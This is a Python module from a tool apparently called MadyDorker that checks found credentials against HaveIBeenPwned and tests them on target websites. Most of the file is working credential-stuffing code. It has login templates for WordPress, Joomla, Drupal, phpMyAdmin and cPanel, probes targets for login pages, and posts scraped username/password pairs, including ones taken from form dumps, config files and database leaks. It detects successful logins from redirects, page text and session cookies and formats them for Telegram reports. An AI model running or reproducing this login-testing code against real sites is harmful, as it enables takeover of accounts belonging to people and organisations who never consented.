"""
Credential Tester — Test found credentials against services & breach databases

v7.1 Module — MadyDorker

Features:
1. HaveIBeenPwned breach database lookup (email + password)
2. Multi-service login testing with intelligent rate limiting
3. Password strength analysis
4. Credential pair scoring and dedup
5. Async batch processing with configurable concurrency

Config fields:
    credential_testing_enabled: bool (True)
    hibp_api_key: str ("")  — HaveIBeenPwned API key (k-anonymity for passwords is free)
    credential_test_services: list (default service set)
    credential_test_concurrent: int (3)
    credential_test_timeout: float (15.0)
"""

import re
import asyncio
import hashlib
import aiohttp
import time
from typing import Any, Dict, List, Optional, Set, Tuple
from dataclasses import dataclass, field
from datetime import datetime
from loguru import logger


# ═══════════════════════════════════════════════════════════════
#   DATA CLASSES
# ═══════════════════════════════════════════════════════════════

@dataclass
class BreachResult:
    """Result of a breach database lookup."""
    email: str
    breached: bool = False
    breach_count: int = 0
    breaches: List[Dict[str, Any]] = field(default_factory=list)
    paste_count: int = 0
    password_pwned: bool = False
    password_pwned_count: int = 0
    error: str = ""
    checked_at: str = field(default_factory=lambda: datetime.now().isoformat())


@dataclass
class CredentialPair:
    """A username/password pair found during scanning."""
    username: str
    password: str
    source_url: str = ""
    source_type: str = ""  # form_dump, config_file, database_leak, etc.
    confidence: float = 0.5
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())


@dataclass
class LoginTestResult:
    """Result of testing a credential pair against a service."""
    service: str
    url: str
    username: str
    success: bool = False
    response_code: int = 0
    redirect_url: str = ""
    error: str = ""
    indicators: List[str] = field(default_factory=list)  # Why we think it worked/failed


@dataclass
class CredentialReport:
    """Full credential testing report for a target."""
    target: str
    credentials_found: int = 0
    credentials_tested: int = 0
    successful_logins: int = 0
    breached_emails: int = 0
    weak_passwords: int = 0
    results: List[LoginTestResult] = field(default_factory=list)
    breach_results: List[BreachResult] = field(default_factory=list)
    elapsed: float = 0.0


# ═══════════════════════════════════════════════════════════════
#   PASSWORD ANALYSIS
# ═══════════════════════════════════════════════════════════════

# Common weak passwords (top 100)
WEAK_PASSWORDS = frozenset({
    "123456", "password", "12345678", "qwerty", "123456789", "12345",
    "1234", "111111", "1234567", "dragon", "123123", "baseball",
    "abc123", "football", "monkey", "letmein", "696969", "shadow",
    "master", "666666", "qwertyuiop", "123321", "mustang", "1234567890",
    "michael", "654321", "pussy", "superman", "1qaz2wsx", "7777777",
    "fuckyou", "121212", "000000", "qazwsx", "123qwe", "killer",
    "trustno1", "jordan", "jennifer", "zxcvbnm", "asdfgh", "hunter",
    "buster", "soccer", "harley", "batman", "andrew", "tigger",
    "sunshine", "iloveyou", "fuckme", "2000", "charlie", "robert",
    "thomas", "hockey", "ranger", "daniel", "starwars", "klaster",
    "112233", "george", "asshole", "computer", "michelle", "jessica",
    "pepper", "1111", "zxcvbn", "555555", "11111111", "131313",
    "freedom", "777777", "pass", "fuck", "maggie", "159753",
    "aaaaaa", "ginger", "princess", "joshua", "cheese", "amanda",
    "summer", "love", "ashley", "6969", "nicole", "chelsea",
    "biteme", "matthew", "access", "yankees", "987654321", "dallas",
    "austin", "thunder", "taylor", "matrix", "admin", "password1",
    "welcome", "p@ssw0rd",
})

# Password strength regex patterns
_RE_LOWER = re.compile(r'[a-z]')
_RE_UPPER = re.compile(r'[A-Z]')
_RE_DIGIT = re.compile(r'[0-9]')
_RE_SPECIAL = re.compile(r'[^A-Za-z0-9]')


def password_strength(password: str) -> Tuple[str, float]:
    """Analyze password strength.
    
    Returns:
        (rating, score): rating is 'weak'/'medium'/'strong', score is 0.0-1.0
    """
    if not password:
        return "weak", 0.0
    
    if password.lower() in WEAK_PASSWORDS:
        return "weak", 0.1
    
    score = 0.0
    
    # Length scoring
    length = len(password)
    if length >= 16:
        score += 0.3
    elif length >= 12:
        score += 0.25
    elif length >= 8:
        score += 0.15
    else:
        score += 0.05
    
    # Complexity scoring
    has_lower = bool(_RE_LOWER.search(password))
    has_upper = bool(_RE_UPPER.search(password))
    has_digit = bool(_RE_DIGIT.search(password))
    has_special = bool(_RE_SPECIAL.search(password))
    
    complexity = sum([has_lower, has_upper, has_digit, has_special])
    score += complexity * 0.15
    
    # Pattern penalties
    if password.isdigit():
        score *= 0.5
    if password.isalpha():
        score *= 0.7
    # Sequential chars penalty
    if any(password[i:i+3].isdigit() and 
           int(password[i+1]) == int(password[i]) + 1 and 
           int(password[i+2]) == int(password[i]) + 2
           for i in range(len(password) - 2) if password[i:i+3].isdigit()):
        score *= 0.8
    
    score = min(1.0, max(0.0, score))
    
    if score >= 0.6:
        return "strong", score
    elif score >= 0.35:
        return "medium", score
    return "weak", score


# ═══════════════════════════════════════════════════════════════
#   SERVICE LOGIN TEMPLATES
# ═══════════════════════════════════════════════════════════════

# Common login endpoints and their expected behavior
LOGIN_SERVICES = {
    "wordpress": {
        "url": "/wp-login.php",
        "method": "POST",
        "data_template": {
            "log": "{username}",
            "pwd": "{password}",
            "wp-submit": "Log In",
            "redirect_to": "/wp-admin/",
        },
        "success_indicators": [
            "wp-admin",
            "dashboard",
            "wordpress_logged_in",
        ],
        "failure_indicators": [
            "login_error",
            "incorrect",
            "ERROR",
            "invalid username",
        ],
        "content_type": "application/x-www-form-urlencoded",
    },
    "joomla": {
        "url": "/administrator/index.php",
        "method": "POST",
        "data_template": {
            "username": "{username}",
            "passwd": "{password}",
            "option": "com_login",
            "task": "login",
        },
        "success_indicators": [
            "com_cpanel",
            "administrator/index.php?option=com_cpanel",
            "Control Panel",
        ],
        "failure_indicators": [
            "alertwarning",
            "Username and password do not match",
            "login-form",
        ],
        "content_type": "application/x-www-form-urlencoded",
    },
    "drupal": {
        "url": "/user/login",
        "method": "POST",
        "data_template": {
            "name": "{username}",
            "pass": "{password}",
            "form_id": "user_login_form",
            "op": "Log in",
        },
        "success_indicators": [
            "/user/",
            "log-out",
            "Logged in",
        ],
        "failure_indicators": [
            "Unrecognized username or password",
            "error",
            "user/login",
        ],
        "content_type": "application/x-www-form-urlencoded",
    },
    "phpmyadmin": {
        "url": "/index.php",
        "method": "POST",
        "data_template": {
            "pma_username": "{username}",
            "pma_password": "{password}",
            "server": "1",
        },
        "success_indicators": [
            "phpmyadmin.css",
            "server_databases",
            "navigation",
        ],
        "failure_indicators": [
            "Cannot log in to the MySQL server",
            "#1045",
            "Access denied",
        ],
        "content_type": "application/x-www-form-urlencoded",
    },
    "cpanel": {
        "url": ":2083/login/?login_only=1",
        "method": "POST",
        "data_template": {
            "user": "{username}",
            "pass": "{password}",
        },
        "success_indicators": [
            "security_token",
            "cpsess",
        ],
        "failure_indicators": [
            "failed",
            "invalid login",
        ],
        "content_type": "application/x-www-form-urlencoded",
    },
    "generic_form": {
        "url": "/login",
        "method": "POST",
        "data_template": {
            "username": "{username}",
            "password": "{password}",
        },
        "success_indicators": [
            "dashboard",
            "welcome",
            "account",
            "profile",
            "logout",
            "sign out",
            "302",  # Redirect often means success
        ],
        "failure_indicators": [
            "invalid",
            "incorrect",
            "failed",
            "error",
            "wrong password",
            "try again",
        ],
        "content_type": "application/x-www-form-urlencoded",
    },
}


# ═══════════════════════════════════════════════════════════════
#   CREDENTIAL TESTER
# ═══════════════════════════════════════════════════════════════

class CredentialTester:
    """
    Tests found credentials against target services and breach databases.
    
    Features:
    - HaveIBeenPwned breach lookup (emails + passwords via k-anonymity)
    - Multi-service login testing with rate limiting
    - Password strength analysis
    - Credential deduplication
    - Async batch processing
    
    Config fields:
        credential_testing_enabled: bool (True)
        hibp_api_key: str ("")
        credential_test_concurrent: int (3)
        credential_test_timeout: float (15.0)
    """

    def __init__(
        self,
        config: Any = None,
        reporter: Any = None,
        db: Any = None,
    ):
        self.config = config
        self.reporter = reporter
        self.db = db

        # Config
        self.enabled = True
        self.hibp_api_key = ""
        self.timeout = 15.0
        self.concurrent = 3

        if config:
            self.enabled = getattr(config, "credential_testing_enabled", True)
            self.hibp_api_key = getattr(config, "hibp_api_key", "")
            self.timeout = getattr(config, "credential_test_timeout", 15.0)
            self.concurrent = getattr(config, "credential_test_concurrent", 3)

        # Stats
        self.stats = {
            "emails_checked": 0,
            "emails_breached": 0,
            "passwords_checked": 0,
            "passwords_pwned": 0,
            "logins_tested": 0,
            "logins_success": 0,
            "errors": 0,
        }

        # Rate limiting
        self._last_hibp_call = 0.0
        self._hibp_interval = 1.6  # HIBP rate limit: ~1 req/1.5s
        self._last_login_test: Dict[str, float] = {}
        self._login_interval = 3.0  # seconds between login attempts per service

        # Dedup
        self._checked_emails: Set[str] = set()
        self._checked_creds: Set[str] = set()

        # Semaphore
        self._sem = asyncio.Semaphore(self.concurrent)

        # Shared session (lazy)
        self._session: Optional[aiohttp.ClientSession] = None

    # ─────────────────────────────────────────────
    #   SESSION LIFECYCLE
    # ─────────────────────────────────────────────

    async def _get_session(self) -> aiohttp.ClientSession:
        """Return the shared session, creating lazily if needed."""
        if self._session is None or self._session.closed:
            self._session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=self.timeout),
                headers={
                    "User-Agent": "MadyDorker-CredentialTester/7.0",
                },
            )
        return self._session

    async def close(self):
        """Close the shared aiohttp session."""
        if self._session and not self._session.closed:
            await self._session.close()
            self._session = None

    # ─────────────────────────────────────────────
    #   HAVEIBEENPWNED INTEGRATION
    # ─────────────────────────────────────────────

    async def _hibp_rate_limit(self):
        """Enforce HIBP rate limiting (1 request per 1.6 seconds)."""
        now = time.monotonic()
        elapsed = now - self._last_hibp_call
        if elapsed < self._hibp_interval:
            await asyncio.sleep(self._hibp_interval - elapsed)
        self._last_hibp_call = time.monotonic()

    async def check_email_breaches(self, email: str) -> BreachResult:
        """Check if an email has been in known data breaches.
        
        Uses HaveIBeenPwned API v3. Requires API key for breach lookup.
        Paste lookup is disabled without API key.
        
        Args:
            email: Email address to check
            
        Returns:
            BreachResult with breach details
        """
        result = BreachResult(email=email)
        
        if email in self._checked_emails:
            return result
        self._checked_emails.add(email)

        if not self.hibp_api_key:
            result.error = "No HIBP API key configured"
            logger.debug(f"[CredTest] Skipping HIBP breach check (no API key) for {email}")
            return result

        session = await self._get_session()

        try:
            await self._hibp_rate_limit()

            headers = {
                "hibp-api-key": self.hibp_api_key,
                "User-Agent": "MadyDorker-CredentialTester/7.0",
            }

            # Check breaches
            async with session.get(
                f"https://haveibeenpwned.com/api/v3/breachedaccount/{email}?truncateResponse=false",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    breaches = await resp.json()
                    result.breached = True
                    result.breach_count = len(breaches)
                    for b in breaches[:20]:  # Cap at 20 for report size
                        result.breaches.append({
                            "name": b.get("Name", ""),
                            "domain": b.get("Domain", ""),
                            "date": b.get("BreachDate", ""),
                            "count": b.get("PwnCount", 0),
                            "data_classes": b.get("DataClasses", []),
                        })
                    self.stats["emails_breached"] += 1
                    logger.info(f"[CredTest] {email} found in {len(breaches)} breaches")
                elif resp.status == 404:
                    result.breached = False
                    logger.debug(f"[CredTest] {email} not found in breaches")
                elif resp.status == 429:
                    result.error = "HIBP rate limited"
                    logger.warning("[CredTest] HIBP rate limit hit, backing off")
                    self._hibp_interval *= 1.5  # Back off
                else:
                    result.error = f"HIBP HTTP {resp.status}"

            self.stats["emails_checked"] += 1

            # Check pastes (separate endpoint)
            await self._hibp_rate_limit()
            try:
                async with session.get(
                    f"https://haveibeenpwned.com/api/v3/pasteaccount/{email}",
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as paste_resp:
                    if paste_resp.status == 200:
                        pastes = await paste_resp.json()
                        result.paste_count = len(pastes)
            except Exception:
                pass  # Paste check is best-effort

        except Exception as e:
            result.error = str(e)[:200]
            self.stats["errors"] += 1
            logger.debug(f"[CredTest] HIBP check error for {email}: {e}")

        return result

    async def check_password_pwned(self, password: str) -> Tuple[bool, int]:
        """Check if a password has been seen in data breaches.
        
        Uses k-anonymity model: only sends first 5 chars of SHA-1 hash to HIBP.
        NO API key required. Does NOT send the actual password.
        
        Args:
            password: Password to check
            
        Returns:
            (is_pwned, count): Whether password was found and how many times
        """
        sha1 = hashlib.sha1(password.encode("utf-8")).hexdigest().upper()
        prefix = sha1[:5]
        suffix = sha1[5:]

        session = await self._get_session()

        try:
            await self._hibp_rate_limit()

            async with session.get(
                f"https://api.pwnedpasswords.com/range/{prefix}",
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    text = await resp.text()
                    for line in text.splitlines():
                        parts = line.strip().split(":")
                        if len(parts) == 2 and parts[0] == suffix:
                            count = int(parts[1])
                            self.stats["passwords_pwned"] += 1
                            self.stats["passwords_checked"] += 1
                            return True, count
                    self.stats["passwords_checked"] += 1
                    return False, 0
                else:
                    logger.debug(f"[CredTest] Password range check failed: HTTP {resp.status}")

        except Exception as e:
            logger.debug(f"[CredTest] Password check error: {e}")
            self.stats["errors"] += 1

        return False, 0

    # ─────────────────────────────────────────────
    #   LOGIN TESTING
    # ─────────────────────────────────────────────

    async def _login_rate_limit(self, service: str):
        """Enforce rate limiting per service."""
        now = time.monotonic()
        last = self._last_login_test.get(service, 0.0)
        elapsed = now - last
        if elapsed < self._login_interval:
            await asyncio.sleep(self._login_interval - elapsed)
        self._last_login_test[service] = time.monotonic()

    async def test_login(
        self,
        base_url: str,
        username: str,
        password: str,
        service: str = "generic_form",
    ) -> LoginTestResult:
        """Test a credential pair against a specific service login.
        
        Args:
            base_url: Base URL of the target (e.g. https://example.com)
            username: Username/email to test
            password: Password to test
            service: Service template name from LOGIN_SERVICES
            
        Returns:
            LoginTestResult with success/failure details
        """
        template = LOGIN_SERVICES.get(service, LOGIN_SERVICES["generic_form"])
        
        # Build login URL
        login_path = template["url"]
        if login_path.startswith(":"):
            # Port-based URL (e.g. cPanel :2083)
            from urllib.parse import urlparse
            parsed = urlparse(base_url)
            login_url = f"{parsed.scheme}://{parsed.hostname}{login_path}"
        else:
            login_url = base_url.rstrip("/") + login_path

        result = LoginTestResult(
            service=service,
            url=login_url,
            username=username,
        )

        # Dedup
        cred_key = f"{service}:{login_url}:{username}:{password}"
        if cred_key in self._checked_creds:
            result.error = "Already tested"
            return result
        self._checked_creds.add(cred_key)

        # Rate limit
        await self._login_rate_limit(service)

        session = await self._get_session()

        # Build form data
        form_data = {}
        for key, val in template["data_template"].items():
            form_data[key] = val.replace("{username}", username).replace("{password}", password)

        try:
            async with self._sem:
                async with session.post(
                    login_url,
                    data=form_data,
                    allow_redirects=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ssl=False,
                    headers={
                        "Content-Type": template.get("content_type", "application/x-www-form-urlencoded"),
                        "Referer": login_url,
                    },
                ) as resp:
                    result.response_code = resp.status
                    body = await resp.text(errors="ignore")
                    body_lower = body.lower()

                    # Check for redirect (often indicates success)
                    if resp.status in (301, 302, 303):
                        redirect = resp.headers.get("Location", "")
                        result.redirect_url = redirect
                        redirect_lower = redirect.lower()

                        # Check if redirect goes to a success page
                        for indicator in template["success_indicators"]:
                            if indicator.lower() in redirect_lower:
                                result.success = True
                                result.indicators.append(f"redirect_to:{indicator}")
                                break

                        # Check if redirect goes back to login (failure)
                        if not result.success:
                            for indicator in template["failure_indicators"]:
                                if indicator.lower() in redirect_lower:
                                    result.indicators.append(f"redirect_fail:{indicator}")
                                    break

                    elif resp.status == 200:
                        # Check response body for success/failure indicators
                        for indicator in template["success_indicators"]:
                            if indicator.lower() in body_lower:
                                result.success = True
                                result.indicators.append(f"body_match:{indicator}")
                                break

                        if not result.success:
                            for indicator in template["failure_indicators"]:
                                if indicator.lower() in body_lower:
                                    result.indicators.append(f"body_fail:{indicator}")
                                    break

                        # Check Set-Cookie for session tokens (strong success signal)
                        cookies = resp.headers.getall("Set-Cookie", [])
                        for cookie in cookies:
                            # Extract only the cookie name (before '=')
                            cookie_name = cookie.split("=", 1)[0].strip().lower()
                            for token_name in ("session", "auth_token", "logged_in",
                                               "wordpress_logged_in", "cpsess"):
                                if cookie_name == token_name or cookie_name.startswith(token_name + "_"):
                                    result.success = True
                                    result.indicators.append(f"cookie:{token_name}")
                                    break

            self.stats["logins_tested"] += 1
            if result.success:
                self.stats["logins_success"] += 1
                logger.info(
                    f"[CredTest] LOGIN SUCCESS: {service} @ {login_url} "
                    f"user={username} indicators={result.indicators}"
                )
            else:
                logger.debug(
                    f"[CredTest] Login failed: {service} @ {login_url} "
                    f"user={username} code={result.response_code}"
                )

        except asyncio.TimeoutError:
            result.error = "Timeout"
            self.stats["errors"] += 1
        except Exception as e:
            result.error = str(e)[:200]
            self.stats["errors"] += 1
            logger.debug(f"[CredTest] Login test error: {e}")

        return result

    async def test_credentials_against_target(
        self,
        base_url: str,
        credentials: List[CredentialPair],
        services: Optional[List[str]] = None,
    ) -> CredentialReport:
        """Test a list of credentials against a target using multiple service templates.
        
        Args:
            base_url: Base URL of the target
            credentials: List of CredentialPair to test
            services: Service templates to try (default: auto-detect)
            
        Returns:
            CredentialReport with all results
        """
        start_time = time.monotonic()
        report = CredentialReport(
            target=base_url,
            credentials_found=len(credentials),
        )

        if not services:
            services = await self._detect_services(base_url)

        for cred in credentials:
            # Password analysis
            strength, score = password_strength(cred.password)
            if strength == "weak":
                report.weak_passwords += 1

            # Test against each detected service
            for service in services:
                result = await self.test_login(
                    base_url=base_url,
                    username=cred.username,
                    password=cred.password,
                    service=service,
                )
                report.results.append(result)
                report.credentials_tested += 1
                if result.success:
                    report.successful_logins += 1

        report.elapsed = time.monotonic() - start_time
        return report

    async def _detect_services(self, base_url: str) -> List[str]:
        """Auto-detect which login services a target supports.
        
        Probes common login paths to determine CMS/service type.
        """
        services = []
        session = await self._get_session()
        
        probes = {
            "wordpress": "/wp-login.php",
            "joomla": "/administrator/index.php",
            "drupal": "/user/login",
            "phpmyadmin": "/phpmyadmin/index.php",
        }

        tasks = []
        for service, path in probes.items():
            url = base_url.rstrip("/") + path
            tasks.append((service, url))

        for service, url in tasks:
            try:
                async with session.get(
                    url,
                    allow_redirects=True,
                    timeout=aiohttp.ClientTimeout(total=8),
                    ssl=False,
                ) as resp:
                    if resp.status == 200:
                        text = await resp.text(errors="ignore")
                        text_lower = text.lower()
                        # Verify it's actually a login form
                        if "password" in text_lower and ("login" in text_lower or "sign in" in text_lower):
                            services.append(service)
                            logger.debug(f"[CredTest] Detected {service} login at {url}")
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        # Always try generic as fallback
        if not services:
            services.append("generic_form")

        return services

    # ─────────────────────────────────────────────
    #   FULL CREDENTIAL CHECK
    # ─────────────────────────────────────────────

    async def full_credential_check(
        self,
        email: str,
        password: Optional[str] = None,
    ) -> BreachResult:
        """Full credential check: breach lookup + password pwned check.
        
        Args:
            email: Email to check against breach databases
            password: Optional password to check via k-anonymity
            
        Returns:
            BreachResult with all findings
        """
        result = await self.check_email_breaches(email)

        if password:
            is_pwned, count = await self.check_password_pwned(password)
            result.password_pwned = is_pwned
            result.password_pwned_count = count

        return result

    async def batch_breach_check(self, emails: List[str]) -> List[BreachResult]:
        """Check multiple emails against breach databases.
        
        Respects HIBP rate limits — processes sequentially.
        
        Args:
            emails: List of emails to check
            
        Returns:
            List of BreachResult
        """
        results = []
        unique = list(dict.fromkeys(emails))  # Dedup preserving order

        for email in unique:
            if not email or "@" not in email:
                continue
            result = await self.check_email_breaches(email)
            results.append(result)

        return results

    # ─────────────────────────────────────────────
    #   REPORTING
    # ─────────────────────────────────────────────

    def format_breach_for_telegram(self, result: BreachResult) -> str:
        """Format a breach result for Telegram notification."""
        if not result.breached and not result.password_pwned:
            emoji = "✅"
            status = "NOT found in any breaches"
        elif result.breached:
            emoji = "🚨"
            status = f"Found in {result.breach_count} breaches!"
        else:
            emoji = "⚠️"
            status = "Email clean, but password compromised"

        lines = [
            f"{emoji} <b>Breach Check: {result.email}</b>",
            f"Status: {status}",
        ]

        if result.breaches:
            lines.append("\n<b>Breaches:</b>")
            for b in result.breaches[:10]:
                date = b.get("date", "unknown")
                count = b.get("count", 0)
                name = b.get("name", "Unknown")
                lines.append(f"  • {name} ({date}) — {count:,} records")
                data_classes = b.get("data_classes", [])
                if data_classes:
                    lines.append(f"    Data: {', '.join(data_classes[:5])}")

        if result.password_pwned:
            lines.append(
                f"\n🔑 Password seen {result.password_pwned_count:,} times in breaches!"
            )

        if result.paste_count:
            lines.append(f"\n📋 Found in {result.paste_count} pastes")

        return "\n".join(lines)

    def format_login_report_for_telegram(self, report: CredentialReport) -> str:
        """Format credential testing report for Telegram."""
        lines = [
            f"🔐 <b>Credential Test Report</b>",
            f"Target: <code>{report.target}</code>",
            f"━━━━━━━━━━━━━━━━━━━━",
            f"Credentials found: {report.credentials_found}",
            f"Tests performed: {report.credentials_tested}",
            f"Successful logins: {report.successful_logins}",
            f"Weak passwords: {report.weak_passwords}",
            f"Time: {report.elapsed:.1f}s",
        ]

        if report.successful_logins > 0:
            lines.append("\n🚨 <b>Successful Logins:</b>")
            for r in report.results:
                if r.success:
                    lines.append(
                        f"  ✅ {r.service} — {r.username}\n"
                        f"     URL: {r.url}\n"
                        f"     Evidence: {', '.join(r.indicators[:3])}"
                    )

        if report.breach_results:
            breached = [b for b in report.breach_results if b.breached]
            if breached:
                lines.append(f"\n🔍 <b>Breached Emails: {len(breached)}</b>")
                for b in breached[:5]:
                    lines.append(f"  • {b.email} — {b.breach_count} breaches")

        return "\n".join(lines)

    def get_stats(self) -> Dict[str, Any]:
        """Return current stats."""
        return dict(self.stats)
